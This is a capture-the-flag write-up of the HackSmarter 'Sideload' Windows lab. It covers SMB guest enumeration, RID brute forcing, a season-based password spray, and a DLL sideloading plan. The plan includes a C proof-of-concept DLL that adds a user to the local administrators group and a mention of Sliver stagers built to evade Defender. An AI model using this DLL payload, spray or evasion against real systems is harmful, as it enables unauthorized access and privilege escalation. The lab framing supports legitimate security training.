---
title: "HackSmarter: Sideload"
categories: ctf
tags: [windows, workgroup, smb, password-spraying, dll-sideloading, dll-hijacking, sliver]
ctf:
  platform: HackSmarter
  machine: Sideload
  os: Windows
  foothold: guest SMB access and a targeted password spray for jade.moreno
---

A standalone Windows workstation in a workgroup, intended as a pivot point into a wider engagement. Guest SMB access exposes a non-standard `IT` share that leaks internal notes and tooling. A targeted password spray built from the year and seasons recovers a user account with write access to that share, setting up a DLL sideloading attack against software staff run from it. Windows Defender is present, so the payload is generated with Sliver to bypass signature detection.

* TOC
{:toc}

## Scenario

As a member of the Red Team our objective is to establish initial access by compromising a critical Windows workstation. The machine is in a workgroup and not domain-joined, but it is a strategic pivot point for moving laterally later in the engagement.

```
export IP=10.1.65.128
```

## Enumeration

Because this is a workgroup host, the usual AD services should be absent. A targeted Windows fingerprint confirms this: ports 88 (Kerberos), 389/3268 (LDAP) and 464 (kpasswd) are filtered, while SMB on 445 is open.

```
sudo nmap -sS -sV -p 53,88,135,139,389,445,464,593,636,3268,3269,5985,5986,9389,47001 -oA scans/windows_ports $IP
```

```
PORT      STATE    SERVICE       VERSION
135/tcp   open     msrpc         Microsoft Windows RPC
139/tcp   open     netbios-ssn   Microsoft Windows netbios-ssn
445/tcp   open     microsoft-ds?
...others filtered...
Service Info: OS: Windows
```

With no Kerberos, LDAP or AD, there is no domain to attack. SMB is the way in.

## SMB enumeration

Fingerprinting the SMB service:

```
nxc smb $IP
```

```
SMB  10.1.65.128  445  EC2AMAZ-KQH42LS  [*] Windows 11 / Server 2025 Build 26100 x64 (name:EC2AMAZ-KQH42LS) (signing:False) (SMBv1:None)
```

Anonymous access is denied, but the guest account is enabled and can enumerate shares.

```
nxc smb $IP -u '' -p '' --shares     # anonymous: STATUS_ACCESS_DENIED
nxc smb $IP -u 'guest' -p '' --shares
```

```
Share           Permissions     Remark
-----           -----------     ------
ADMIN$                          Remote Admin
C$                              Default share
IPC$            READ            Remote IPC
IT              READ
```

Guest has READ on a non-standard `IT` share, which is worth a look.

### Accessing the IT share

```
smbclient \\\\$IP\\IT -U "guest"
```

![Browsing the IT share as guest](/assets/img/hacksmarter-sideload/01.png)

The share holds several files:

- `Eula.txt`
- `notes.txt`: "Remote into the computers of Finance department to fix serial key issues"
- `Penetration Test Result.pdf`
- `RDCMan.exe`

![Penetration Test Result PDF from the IT share](/assets/img/hacksmarter-sideload/02.png)

The presence of `RDCMan.exe` and notes about remoting into other machines hint at the intended pivot and at software that could be hijacked.

## User enumeration

A RID brute force over the guest session enumerates local accounts.

```
nxc smb $IP -u 'guest' -p '' --rid-brute
```

```
500: EC2AMAZ-KQH42LS\Administrator (SidTypeUser)
501: EC2AMAZ-KQH42LS\Guest (SidTypeUser)
503: EC2AMAZ-KQH42LS\DefaultAccount (SidTypeUser)
504: EC2AMAZ-KQH42LS\WDAGUtilityAccount (SidTypeUser)
1000: EC2AMAZ-KQH42LS\jade.moreno (SidTypeUser)
1002: EC2AMAZ-KQH42LS\lewis.hopkins (SidTypeUser)
```

![RID brute force user enumeration](/assets/img/hacksmarter-sideload/03.png)

The same two non-default users show up via impacket's lookupsid, confirming the list.

```
impacket-lookupsid anonymous@$IP -no-pass
```

The real user accounts are `jade.moreno` and `lewis.hopkins`.

![Context behind building a tailored password list](/assets/img/hacksmarter-sideload/04.png)

## Exploitation

### Targeted password spray

Rather than a large wordlist, we build a small tailored one. Weak passwords on these hosts commonly combine the year, a capital letter and a common word such as a season.

![Generating a custom year and seasons wordlist](/assets/img/hacksmarter-sideload/05.png)

SMB here tends to time out with NetBIOS errors, so a timeout longer than 120 seconds is more reliable during the spray.

![Password spray with an extended timeout](/assets/img/hacksmarter-sideload/06.png)

The spray recovers credentials for `jade.moreno:REDACTED`.

### jade.moreno write access to the IT share

Re-checking share permissions with the new credentials shows jade.moreno has read and write on the `IT` share seen earlier.

```
nxc smb $IP -u $user -p $pass --shares
```

![Share permissions for jade.moreno](/assets/img/hacksmarter-sideload/07.png)

![Write access confirmed on the IT share](/assets/img/hacksmarter-sideload/08.png)

### DLL sideloading setup

With write access to a share that staff run software from, the plan is a [DLL hijack / sideload](https://hacktricks.wiki/en/windows-hardening/windows-local-privilege-escalation/dll-hijacking/index.html). The classic proof-of-concept DLL simply adds a user to the local administrators group on load:

```c
// x64: x86_64-w64-mingw32-gcc windows_dll.c -shared -o output.dll
#include <windows.h>
BOOL WINAPI DllMain (HANDLE hDll, DWORD dwReason, LPVOID lpReserved){
    if (dwReason == DLL_PROCESS_ATTACH){
        system("cmd.exe /k net localgroup administrators user /add");
        ExitProcess(0);
    }
    return TRUE;
}
```

There is a catch: Windows Defender is running, and any file dropped into the share is scanned, so a plain PoC DLL with known signatures will be caught. To get around this, the payload is generated with [Sliver](https://github.com/BishopFox/sliver) using a Defender bypass workflow, which produces a stager suitable for execution.

![Generating a Defender-safe stager with Sliver](/assets/img/hacksmarter-sideload/09.png)

The remaining work is to identify which DLL the target software loads from the share and to place the malicious DLL accordingly so it is sideloaded when the application runs.

## References

- [HackTricks: DLL hijacking](https://hacktricks.wiki/en/windows-hardening/windows-local-privilege-escalation/dll-hijacking/index.html)
- [Sliver C2](https://github.com/BishopFox/sliver)
- [NetExec](https://github.com/Pennyw0rth/NetExec)
